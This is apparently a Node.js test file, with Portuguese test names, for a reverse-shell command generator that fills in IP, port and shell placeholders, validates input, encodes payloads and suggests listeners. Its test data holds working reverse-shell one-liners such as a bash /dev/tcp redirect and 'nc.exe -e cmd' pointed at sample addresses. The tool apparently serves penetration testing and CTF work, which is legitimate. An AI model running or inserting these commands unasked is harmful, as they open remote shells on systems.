'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const lib = require('../public/lib.js');

test('fillPlaceholders substitui ip/porta/shell', () => {
  const out = lib.fillPlaceholders('{shell} -i >& /dev/tcp/{ip}/{port} 0>&1', {
    ip: '10.0.0.5',
    port: '4444',
    shell: 'bash'
  });
  assert.equal(out, 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1');
});

test('fillPlaceholders mantem placeholder quando campo vazio', () => {
  const out = lib.fillPlaceholders('nc {ip} {port}', { ip: '', port: '', shell: '' });
  assert.equal(out, 'nc {ip} {port}');
});

test('isValidIp aceita IPv4 valido', () => {
  assert.equal(lib.isValidIp('10.10.10.10'), true);
  assert.equal(lib.isValidIp('255.255.255.255'), true);
});

test('isValidIp rejeita octeto fora de faixa', () => {
  assert.equal(lib.isValidIp('10.10.10.999'), false);
  assert.equal(lib.isValidIp('999.1.1.1'), false);
});

test('isValidIp aceita hostname simples', () => {
  assert.equal(lib.isValidIp('target.htb'), true);
});

test('isValidIp rejeita vazio ou com espacos internos', () => {
  assert.equal(lib.isValidIp(''), false);
  assert.equal(lib.isValidIp('10 10 10 10'), false);
});

test('isValidPort aceita faixa 1-65535', () => {
  assert.equal(lib.isValidPort('1'), true);
  assert.equal(lib.isValidPort('65535'), true);
  assert.equal(lib.isValidPort('4444'), true);
});

test('isValidPort rejeita fora de faixa ou nao numerico', () => {
  assert.equal(lib.isValidPort('0'), false);
  assert.equal(lib.isValidPort('65536'), false);
  assert.equal(lib.isValidPort('abc'), false);
  assert.equal(lib.isValidPort(''), false);
});

test('guessExtension detecta powershell', () => {
  const ext = lib.guessExtension(
    { name: 'PowerShell payload', meta: ['windows'] },
    '$client = New-Object ...'
  );
  assert.equal(ext, 'ps1');
});

test('guessExtension detecta python', () => {
  const ext = lib.guessExtension({ name: 'Python', meta: ['linux'] }, 'python3 -c "..."');
  assert.equal(ext, 'py');
});

test('guessExtension usa .sh como fallback linux/mac', () => {
  const ext = lib.guessExtension(
    { name: 'Bash -i', meta: ['linux', 'mac'] },
    'bash -i >& /dev/tcp/1.1.1.1/4444 0>&1'
  );
  assert.equal(ext, 'sh');
});

test('guessExtension usa .bat como fallback windows', () => {
  const ext = lib.guessExtension({ name: 'nc.exe -e', meta: ['windows'] }, 'nc.exe 1.1.1.1 4444 -e cmd');
  assert.equal(ext, 'bat');
});

test('slugify normaliza acentos e espacos', () => {
  assert.equal(lib.slugify('Bash -i'), 'bash-i');
  assert.equal(lib.slugify('PowerShell +stderr payload'), 'powershell-stderr-payload');
});

test('encodePayload base64 ida e volta', () => {
  const encoded = lib.encodePayload('echo oi', 'base64');
  assert.equal(Buffer.from(encoded, 'base64').toString('utf8'), 'echo oi');
});

test('encodePayload url-encode escapa espacos e caracteres especiais', () => {
  const encoded = lib.encodePayload('a b&c', 'url');
  assert.equal(encoded, 'a%20b%26c');
});

test('encodePayload none/invalido retorna texto original', () => {
  assert.equal(lib.encodePayload('abc', 'none'), 'abc');
  assert.equal(lib.encodePayload('abc', 'xyz'), 'abc');
});

test('osTagsOf separa tags de SO dos tipos de comando', () => {
  const tags = lib.osTagsOf(['linux', 'mac', 'ReverseShell']);
  assert.deepEqual(tags, ['linux', 'mac']);
});

test('typeTagOf encontra a categoria conhecida', () => {
  assert.equal(lib.typeTagOf(['linux', 'BindShell']), 'BindShell');
  assert.equal(lib.typeTagOf(['linux']), 'Outro');
});

test('suggestListenerIndex sugere nc por padrao', () => {
  const listeners = [
    ['nc', 'nc -lvnp {port}'],
    ['msfconsole', 'msfconsole -q -x "..."'],
    ['hoaxshell', 'python3 ... hoaxshell ...']
  ];
  const idx = lib.suggestListenerIndex({ name: 'Bash -i', command: 'bash -i ...' }, listeners);
  assert.equal(idx, 0);
});

test('suggestListenerIndex sugere msfconsole para meterpreter', () => {
  const listeners = [
    ['nc', 'nc -lvnp {port}'],
    ['msfconsole', 'msfconsole -q -x "..."']
  ];
  const idx = lib.suggestListenerIndex({ name: 'Meterpreter x64', command: 'msfvenom ...' }, listeners);
  assert.equal(idx, 1);
});
